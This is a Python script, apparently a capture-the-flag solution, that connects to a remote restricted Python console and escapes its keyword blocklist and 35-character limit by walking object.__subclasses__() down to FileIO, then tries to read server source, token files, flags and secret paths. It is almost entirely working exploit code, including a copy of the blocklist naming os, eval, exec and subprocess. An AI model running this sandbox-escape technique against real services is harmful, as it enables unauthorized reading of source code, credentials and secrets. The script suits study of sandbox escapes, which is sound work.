import socket

HOST, PORT = "ctf.schlisa.org", 32512
BLOCKED = ["os","sys","import","eval","exec","subprocess","system",
           "__builtins__","__class__","__dict__","compile","open",
           "breakpoint","pdb","input","help"]

def check(line):
    s = line.strip()
    assert len(s) <= 35, f"too long ({len(s)}): {s!r}"
    for b in BLOCKED:
        assert b not in s, f"blocked term {b!r} in {s!r}"
    return s

class Console:
    def __init__(self):
        self.s = socket.create_connection((HOST, PORT), timeout=10)

    def recv_until_prompt(self, timeout=5):
        self.s.settimeout(timeout)
        out = b""
        try:
            while True:
                chunk = self.s.recv(4096)
                if not chunk:
                    break
                out += chunk
                if out.rstrip().endswith(b"lisa-quant>"):
                    break
        except socket.timeout:
            pass
        return out.decode(errors="replace")

    def send(self, line):
        line = check(line)
        self.s.sendall((line + "\n").encode())
        return self.recv_until_prompt()

c = Console()
c.recv_until_prompt()

prefix = [
    "s=object.__subclasses__()",
    "n='_IOBase'",
    "t=[c for c in s if c.__name__==n]",
    "t=t[0]",
    "u=t.__subclasses__()",
    "n='_RawIOBase'",
    "v=[c for c in u if c.__name__==n]",
    "v=v[0]",
    "w=v.__subclasses__()",
    "n='FileIO'",
    "f=[c for c in w if c.__name__==n]",
    "f=f[0]",
]
for cmd in prefix:
    c.send(cmd)

candidates = [
    "/app/server.py",
    "/app/token.txt",
    "/app/audit_token.txt",
    "/app/flag.txt",
    "/flag.txt",
    "/flag",
    "/token.txt",
    "/audit_token.txt",
    "/root/flag.txt",
    "/app/secrets/token.txt",
]
for path in candidates:
    out = c.send(f"g=f('{path}')")
    if "Exception" in out:
        print(f"{path} -> {out.strip().splitlines()[0]}")
        continue
    out2 = c.send("print(g.read())")
    body = out2.split("lisa-quant>")[0].strip()
    print(f"{path} -> OK: {body[:300]}")
